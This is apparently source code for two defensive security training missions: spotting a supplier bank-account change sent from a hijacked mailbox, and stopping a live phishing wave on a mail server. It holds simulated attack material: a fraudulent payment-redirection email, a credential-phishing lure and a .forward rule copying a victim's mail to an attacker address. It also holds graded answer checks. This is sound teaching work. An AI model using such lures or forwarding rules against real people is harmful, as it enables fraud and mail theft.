    brief: `The supplier **Kestrel Ropes** has a new bank account. The message comes from the right address, in the middle of a real conversation, and every technical check says **pass**.\n\nThis is the most expensive kind of phishing. There is no malware and no fake page. Somebody has taken over the mailbox of the supplier, read along for weeks, and then wrote one message at the right moment.\n\nSo you have to compare the message with the ones before it, and check the change in a way the attacker does not control.\n\nThe conversation is in \`~/inbox\`, oldest first. The phone list is \`~/contacts.csv\`, and the payments of this week are in \`~/payments.csv\`. Payments marked **approved** go out tonight.`,
    build(w) {
      const flag = (this._flag = flagFor('call-first')),
        home = `198.51.100.${rand(30, 60)}`,
        bad = (this._ip = `203.0.113.${rand(20, 220)}`),
        acct = () => `TB${rand(10, 99)} ${rand(1000, 9999)} ${rand(1000, 9999)}`.replace(/ /g, '-'),
        old = acct(),
        now = (this._acct = acct()),
        phone = (this._phone = `555-01${rand(10, 49)}`),
        trap = (this._trap = `555-01${rand(50, 99)}`);
      const me = 'Yusuf <yusuf@tayri.lab>',
        them = 'Kestrel Ropes, Billing <billing@kestrelropes.example>',
        day = 24 * 60 * MIN,
        t0 = at(8, 50);
      const msg = (k, days, from, subject, text, ip, agent) => {
        const t = t0 - days * day,
          ours = from === me;
        return {
          raw: compose({
            from,
            to: ours ? them : me,
            subject,
            text,
            t,
            agent,
            origin: ip,
            id: `${k}.2207@${ours ? LAB : 'kestrelropes.example'}`,
            answers: k > 1 ? `${k - 1}.2207@${ours ? 'kestrelropes.example' : LAB}` : '',
            route: [
              ours ? inside('yusuf', ip, t + 1000) : outside(`198.51.100.20`, 'mail.kestrelropes.example', t + 3000),
            ],
            auth: [
              MX,
              `spf=pass smtp.mailfrom=${ours ? LAB : 'kestrelropes.example'}`,
              `dkim=pass header.d=${ours ? LAB : 'kestrelropes.example'}`,
              `dmarc=pass header.from=${ours ? LAB : 'kestrelropes.example'}`,
            ],
          }),
        };
      };
      const list = (this._list = [
        ['P-3101', 'Swiftcrate', acct(), '212.40', 'paid'],
        ['P-3102', 'Kestrel Ropes', old, '1840.00', 'paid'],
        ['P-3103', 'Northpeak', acct(), '690.00', 'paid'],
        ['P-3104', 'Paydesk', acct(), '145.00', 'approved'],
        ['P-3105', 'Kestrel Ropes', now, '7420.00', 'approved'],
        ['P-3106', 'Northpeak', acct(), '318.50', 'approved'],
        ['P-3107', 'Harbor Tents', now, '5160.00', 'approved'],
        ['P-3108', 'Swiftcrate', acct(), '98.20', 'approved'],
      ]);
      soc(w, {
        files: {
          [`${HOME}/contacts.csv`]: own(
            `company,person,phone,checked\nSwiftcrate,Dispatch,555-0107,last spring\nKestrel Ropes,Mona Quill,${phone},when we signed the contract\nNorthpeak,Order desk,555-0104,last autumn\nHarbor Tents,Ravi Teller,555-0102,last autumn\n`,
          ),
          [`${HOME}/payments.csv`]: own(
            `ref,supplier,account,amount,status\n${list.map((r) => r.join(',')).join('\n')}\n`,
          ),
        },
      });
      w.whois = {
        [home]:
          'inetnum:      198.51.100.0 - 198.51.100.127\nnetname:      OFFICE-LINES\ndescr:        Internet for offices, same town as Kestrel Ropes',
        [bad]:
          'inetnum:      203.0.113.0 - 203.0.113.255\nnetname:      RENTED-SERVERS\ndescr:        Servers for rent by the hour',
      };
      addInbox(w, w.hosts.soc, 'analyst', [
        msg(
          1,
          21,
          them,
          'Offer for 60 ropes',
          `Hello Yusuf,\n\n60 ropes at 124.00 would be 7440.00. We can deliver in three weeks.\n\nMona Quill\nKestrel Ropes, ${phone}`,
          home,
          'Plover Mail 8.1',
        ),
        msg(
          2,
          20,
          me,
          'Re: Offer for 60 ropes',
          'Hello Mona,\n\nmake it 7420 and we have a deal. Same account as always?\n\nYusuf',
          '10.10.20.51',
          'Plover Mail 8.2',
        ),
        msg(
          3,
          19,
          them,
          'Re: Offer for 60 ropes',
          `Deal! Yes, the same account as always: ${old}.\n\nThe invoice comes with the delivery.\n\nMona Quill\nKestrel Ropes, ${phone}`,
          home,
          'Plover Mail 8.1',
        ),
        msg(
          4,
          1,
          me,
          'Re: Offer for 60 ropes',
          'The ropes are here, thank you! Please send the invoice, and I will pay it this week.\n\nYusuf',
          '10.10.20.51',
          'Plover Mail 8.2',
        ),
        msg(
          5,
          0,
          them,
          'Re: Offer for 60 ropes',
          `Hello Yusuf,\n\nthe invoice is 7420.00, as agreed. Our bank is changing its systems, so please use our new account from now on: ${now}.\n\nIf you have questions, call me on my new number, ${trap}. It would help us a lot if the payment left today.\n\nMona Quill\nKestrel Ropes`,
          bad,
          'Webmail',
        ),
      ]);
      return SOC;
    },
    audit(w) {
      const rows = w.hosts.soc.fs
          .read(`${HOME}/payments.csv`)
          .split('\n')
          .map((l) => l.trim().split(/\s*,\s*/))
          .filter((r) => /^P-/.test(r[0])),
        now = (ref) => rows.find((r) => r[0] === ref),
        bad = this._list.filter((r) => r[2] === this._acct),
        rest = this._list.filter((r) => r[2] !== this._acct);
      return [
        [bad.every((r) => now(r[0])?.[4]?.toLowerCase() === 'hold'), 'no money goes to the new account tonight'],
        [rest.every((r) => now(r[0])?.join() === r.join()), 'all other payments are as they were'],
        [rows.length === this._list.length, 'no payment has disappeared from the list'],
      ];
    },
    steps: [
      {
        do: 'Begin with the technical checks. What does our server say about **DMARC** for message 5, the one with the new account?',
        hint: 'grep -A3 "^Authentication" inbox/5.eml   Read the word after dmarc=',
        ask: {
          accept: ['pass', 'dmarc=pass', 'passed'],
          why: 'So it really came from the mail server of Kestrel Ropes. The check proves which server sent it, not who was sitting at the keyboard.',
          nope: 'It is one word, right after dmarc=',
        },
      },
      {
        do: 'This mail server also notes the address of the computer where a message was **written**. Compare all five messages. From which address was message 5 written?',
        hint: 'grep Originating inbox/*.eml   Then look up both addresses of Kestrel Ropes:   whois ADDRESS',
        ask: {
          accept() {
            return this._ip;
          },
          why: 'Until now the messages came from an office line. This one came from a rented server. Somebody else is in that mailbox.',
          nope: 'It is in the square brackets, in the line of 5.eml.',
        },
      },
      {
        do: 'What does the message want to change? Give the **new account** number.',
        hint: 'grep TB inbox/*.eml   All accounts here begin with TB.',
        ask: {
          accept() {
            return this._acct;
          },
          why: 'Price, goods and tone are all right, because the attacker has read everything. Only the account is different.',
          nope: 'Two account numbers appear in the conversation. Take the one from message 5.',
        },
      },
      {
        do: 'A changed account is always checked by phone. Which **number** do you call?',
        hint: 'cat contacts.csv   Think about who wrote each of the numbers you have.',
        ask: {
          accept() {
            return this._phone;
          },
          why: 'Mona picks up and knows nothing about a new account. Now Kestrel Ropes can lock the attacker out.',
          nope: 'A number from the suspicious message leads to the person who wrote it. Use one you had before.',
        },
      },
      {
        do: 'Stop the money. In `payments.csv`, set every payment to that account from **approved** to **hold**. Look for the account, not for the supplier. Leave all other payments alone.',
        hint: "grep ACCOUNT payments.csv   then   sed -i '/ACCOUNT/s/approved/hold/' payments.csv   Put in the new account number.",
        check: (p) => p._mission.audit(p.w).every((r) => r[0]),
      },
      submitStep('A second supplier had "changed" to the same account. Check your work and submit the flag.', check),
    ],
  },
  {
    id: 'ph-wave',
    track: 'Phishing',
    level: 5,
    time: 20,
    title: 'Stop a phishing wave',
    brief: `A phishing wave is running against the company **right now**. Every few seconds another copy lands in a mailbox, each with a different sender and subject. Somebody has already typed in a password, and the attacker is reading their mail.\n\nThe order matters. First stop the flow, or you clean up forever. Then take the copies out of the mailboxes before more people open them. Then throw the attacker out of the account, and that means **everything** they have: the password, the open session, and whatever they set up to keep reading.\n\nOne of the copies is in your \`~/inbox\`. The mail server is **mail01** (\`ssh ops@mail01\`). Mailboxes are in \`/var/mail\`, one folder per person, and the log is \`/var/log/mail.log\`.`,
    build(w) {
      const flag = (this._flag = flagFor('wave-broken')),
        ip = (this._ip = `203.0.113.${rand(20, 220)}`),
        link = (this._link = `https://tayri-${pick(['mailbox', 'quarantine', 'storage'])}.example`),
        staff = ['ada', 'bo', 'ines', 'marek', 'oleg', 'priya', 'tove', 'yusuf'],
        who = (this._who = pick(['ada', 'marek', 'oleg', 'priya'])),
        spy = (this._spy = `box${rand(100, 999)}@quickpost.example`),
        pass = (this._pass = strong());
      soc(w);
      const h = mailHost(w, {
        name: 'mail01',
        ips: ['10.10.10.26', '10.10.20.26'],
        dns: ['mail01.tayri.lab'],
        users: {
          ...opsUser,
          ...Object.fromEntries(
            staff.map((n) => [n, { pass: n === who ? pass : strong(), shell: '/usr/sbin/nologin' }]),
          ),
        },
        sudoers: opsSudo,
        services: [{ name: 'dovecot', product: 'Dovecot', version: '2.3.19', port: 993, user: 'dovecot' }],
      });
      const t0 = Date.now() - 50 * MIN;
      const SUBJECT = [
          'Your mailbox is almost full',
          'Three messages are on hold',
          'Please confirm your account',
          'Storage limit reached',
          'Messages could not be delivered',
        ],
        FROM = ['Mail Service', 'IT Support', 'Mailbox Team', 'System Notice'];
      let k = 0;
      const wave = (to, t, more = {}) => {
        const from = `${pick(['service', 'noreply', 'support', 'info'])}@${pick(['brightmill', 'osprey-travel', 'lowtide', 'greenfold', 'citrus-print'])}.example`;
        const raw = compose({
          from: `${pick(FROM)} <${from}>`,
          to: `<${to}@${LAB}>`,
          subject: pick(SUBJECT),
          t,
          text: `Sign in to keep your messages: [open mailbox](${link}/signin)\n\nThis must be done today.`,
          route: [{ from: domainOf(from), name: 'unknown', ip, by: 'mail01.tayri.lab', t: t + 1000 }],
        });
        return deliver(w, h, { ip, from, to, raw, file: `${1700000000 + ++k * 37}.eml`, ...more });
      };
      const good = (this._good = []);
      const put = (to, n, from, subject, text, src) => {
        const t = t0 - rand(60, 900) * MIN,
          file = `${1690000000 + n * 91}.eml`,
          raw = compose({
            from,
            to: `<${to}@${LAB}>`,
            subject,
            t,
            text,
            route: [{ ...outside(src, 'mail.' + from.match(/@([\w.-]+)/)[1], t + 900), by: 'mail01.tayri.lab' }],
          });
        deliver(w, h, { ip: src, from: from.match(/<(.+)>/)[1], to, raw, file, t });
        good.push([`/var/mail/${to}/${file}`, raw]);
      };
      staff.forEach((n, i) => {
        put(
          n,
          i * 3 + 1,
          'Paydesk <no-reply@paydesk.example>',
          'Your payslip is ready',
          'The payslip for last month is ready.\n\n[Open the payslip](https://paydesk.example/documents)',
          '198.51.100.44',
        );
        if (i % 2) put(n, i * 3 + 2, `Ines <ines@${LAB}>`, 'Lunch', 'Soup or noodles?', '10.10.20.37');
      });
      /* the warning of a colleague names the site, and is no copy of the wave */
      put(
        pick(['bo', 'tove', 'yusuf']),
        40,
        `Sam <sam@${LAB}>`,
        'Careful with this one',
        `I got a message that leads to ${link.slice(8)}. I did not open it. Is that one of ours?`,
        '10.10.20.38',
      );
      const first = shuffle(staff.filter((n) => n !== who)).slice(0, 4);
      [who, ...first].forEach((n, i) => wave(n, t0 + i * 2 * MIN, { t: t0 + i * 2 * MIN }));
      staff.forEach((n, i) => mailLogin(w, h, n, `10.10.20.${40 + i}`, t0 - (50 - i * 4) * MIN));
      mailLogin(w, h, 'tove', '198.51.100.77', t0 + 11 * MIN);
      mailLogin(w, h, who, ip, t0 + 16 * MIN);
      h.proc(who, `dovecot/imap [${who} ${ip}]`);
      h.proc('tove', 'dovecot/imap [tove 198.51.100.77]');
      h.fs.put(`/home/${who}/.forward`, `\\${who}, ${spy}\n`, { owner: who, mode: 0o644 });
      h.fs.put('/home/tove/.forward', `# on a trip until Friday, Ines takes over\n\\tove, ines@${LAB}\n`, {
        owner: 'tove',
        mode: 0o644,
      });
      const shown = h.fs
        .list(`/var/mail/${who}`)
        .map((f) => h.fs.read(`/var/mail/${who}/${f}`))
        .find((c) => c.includes(link + '/'));
      addInbox(w, w.hosts.soc, 'analyst', [{ raw: shown }]);
      orderLog(w, h);
      let turn = 0;
      w.every(9000, () => {
        wave(staff[turn++ % staff.length], Date.now());
      });
      return SOC;
    },
    audit(w) {
      const h = w.hosts.mail01,
        u = h.users[this._who],
        mails = h.fs.walk('/var/mail').filter((p) => h.fs.get(p).type === 'f');
      return [
        [
          h.svc.postfix.active && !takes(w, h, { ip: this._ip, from: 'x@lowtide.example' }).ok,
          'the wave no longer gets in',
        ],
        [
          takes(w, h, { ip: '198.51.100.44', from: 'no-reply@paydesk.example' }).ok,
          'normal mail from outside still arrives',
        ],
        [!mails.some((p) => h.fs.read(p).includes(this._link + '/')), 'no copy is left in any mailbox'],
        [this._good.every(([p, raw]) => h.fs.read(p) === raw), 'all genuine messages are still there'],
        [!!u && (u.locked || u.pass !== this._pass), 'the stolen password opens nothing any more'],
        [!h.procs.some((p) => p.cmd.includes(this._ip)), 'the attacker has no open session'],
        [!h.fs.read(`/home/${this._who}/.forward`).includes(this._spy), 'no mail is copied to the attacker'],
        [/ines@/.test(h.fs.read('/home/tove/.forward')), 'the holiday rule of a colleague still works'],
      ];
    },
    steps: [
      {
        do: 'Look at the copy in your inbox. Senders and subjects change with every copy, but they all come from the same machine. Which **IP address**?',
        hint: 'grep "^Received" inbox/1.eml   The address is in the square brackets.',
        ask: {
          accept() {
            return this._ip;
          },
          why: 'Block what stays the same. A rule for the sender would miss the next copy.',
          nope: 'Take the number in the square brackets on the Received line.',
        },
      },
      {
        do: `Stop the flow. On **mail01**, block that address in \`${CLIENTS}\` and reload postfix.`,
        hint: `ssh ops@mail01   then   echo "ADDRESS REJECT" | sudo tee -a ${CLIENTS}   then   sudo systemctl reload postfix   and watch it work with   sudo tail -5 /var/log/mail.log`,
        check: (p) => p._mission.audit(p.w)[0][0],
      },
      {
        do: 'Now take every copy out of the mailboxes. They all contain the same **link**. Be careful: one colleague wrote a real message about it, without the link. That one stays.',
        hint: 'sudo grep -rl LINK /var/mail   lists the files. LINK is the target after href=, from https:// to the end. Then   sudo rm $(sudo grep -rl LINK /var/mail)',
        check: (p) =>
          p._mission
            .audit(p.w)
            .slice(2, 4)
            .every((r) => r[0]),
      },
      {
        do: 'Did the attacker get in? Every login to a mailbox is in the mail log, with the address it came from after `rip=`. **Whose** mailbox did the attacker open?',
        hint: 'sudo grep Login /var/log/mail.log   Look for the address of the wave. Somebody else is only travelling.',
        ask: {
          accept() {
            return this._who;
          },
          why: 'The other login from outside is a colleague on a trip. An unusual address alone is not proof. The same address as the wave is.',
          nope: 'Look for the line whose rip= is the address you blocked.',
        },
      },
      {
        do: 'Give this person a new password. An open session stays open after that, so end it as well.',
        hint: 'sudo passwd NAME   then   sudo pkill -u NAME   Nothing appears while you type a password.',
        check: (p) =>
          p._mission
            .audit(p.w)
            .slice(4, 6)
            .every((r) => r[0]),
      },
      {
        do: 'Last, look for what was left behind. A file called `.forward` in a home folder sends a copy of every new message somewhere else. Remove the one the attacker made.',
        hint: 'sudo cat /home/NAME/.forward   then   sudo rm /home/NAME/.forward',
        check: (p) =>
          p._mission
            .audit(p.w)
            .slice(6)
            .every((r) => r[0]),
      },
      submitStep('Check everything and submit the flag.', check),
    ],
  },
];
